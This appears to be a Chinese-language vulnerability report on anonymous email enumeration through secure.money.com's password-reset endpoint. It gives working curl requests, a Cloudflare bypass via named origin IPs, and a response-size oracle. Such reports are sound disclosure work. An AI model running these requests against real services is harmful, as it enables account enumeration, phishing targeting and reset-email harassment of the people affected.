# secure.money.com /ft_challenge_users/send_forgot_password_email 邮箱存在性枚举

## 结论

匿名（无 Cookie / 无 CSRF token）POST 该接口即可区分邮箱是否已注册，并且对已注册邮箱会**真实发送**一封密码重置邮件。

- 已注册 → `200 application/json`，**12 B**：`{"code":200}`
- 未注册 → `200 application/json`，**37 B**：`{"code":404,"msg":"Incorrect email."}`

## 前置条件

1. 目标为 secure.money.com 的 First-Time Homebuyer Challenge（Rails 风格 `/ft_challenge_users/*` + `?challenge_name=homebuyer`）。
2. 域名可能挂在 Cloudflare 后：`curl` 返回 `403` + `cf-mitigated: challenge` 时，改直连其 AWS ELB 源站：
   `--resolve secure.money.com:443:13.216.4.79`（备用 44.208.110.145），并始终加 `--noproxy '*'`，SNI/Host 保持 `secure.money.com`。
3. 准备一个**自建对照账号**：经 `GET /challenge/homebuyer/sign-up` 走两步注册（step1 取 `authenticity_token` POST `user[name]`/`user[email]`；step2 GET `/challenge/homebuyer?email=..&next_action=sign-up&show_password_modal=true` 再 POST `with_password=true`），用于阳性对照。

## 复现请求

阳性（已注册，自建账号）：

```bash
curl -k -i --noproxy '*' --resolve secure.money.com:443:<ELB_IP> \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0" \
  --data-urlencode "user[email]=<registered@example.com>" \
  "https://secure.money.com/ft_challenge_users/send_forgot_password_email?challenge_name=homebuyer"
```

```
HTTP/2 200
content-type: application/json

{"code":200}
```

阴性（未注册）：

```bash
curl -k -i --noproxy '*' --resolve secure.money.com:443:<ELB_IP> \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0" \
  --data-urlencode "user[email]=zz-17980-nonexist-77@example.com" \
  "https://secure.money.com/ft_challenge_users/send_forgot_password_email?challenge_name=homebuyer"
```

```
HTTP/2 200
content-type: application/json

{"code":404,"msg":"Incorrect email."}
```

CSRF 复核（完全去掉 `authenticity_token`、不带任何 Cookie）：

```bash
curl -k -i --noproxy '*' --resolve secure.money.com:443:<ELB_IP> \
  --data-urlencode "user[email]=<any@example.com>" \
  "https://secure.money.com/ft_challenge_users/send_forgot_password_email?challenge_name=homebuyer"
```

仍返回 `{"code":404,"msg":"Incorrect email."}` → 端点匿名且跳过 CSRF 校验。

## 判据

| 响应 | 含义 |
|---|---|
| `{"code":200}` / 12 B | 邮箱已注册（并已发出重置邮件） |
| `{"code":404,"msg":"Incorrect email."}` / 37 B | 邮箱未注册 |

建议三者交叉：HTTP 状态码（两者都 200，不能只看状态码）、`Content-Length`、响应 body。

## 影响

- 账号存在性 oracle：可用于精准钓鱼名单构建、口令喷洒的账号有效性预筛。
- 邮件轰炸 / 骚扰：对已注册地址反复提交会反复触发真实重置邮件。
- 无 CSRF：可构造第三方页面跨站向受害者邮箱批量触发（低危但可放大骚扰）。
- 本身**不**构成账号接管：重置邮件里的 token 未在本条验证可利用。

## 失败时的常见原因

1. 撞上 Cloudflare challenge（403 + `cf-mitigated`）：没用 `--resolve` 直连 ELB，或没加 `--noproxy '*'`。
2. 忘了 `?challenge_name=homebuyer`：路由不匹配返回 404 页面而非 JSON。
3. 用 JSON body 提交：接口只读 form-urlencoded 的 `user[email]`。
4. 拿真实员工邮箱批量跑：会真的发信，注意授权范围与限速（≥5 s/请求）。
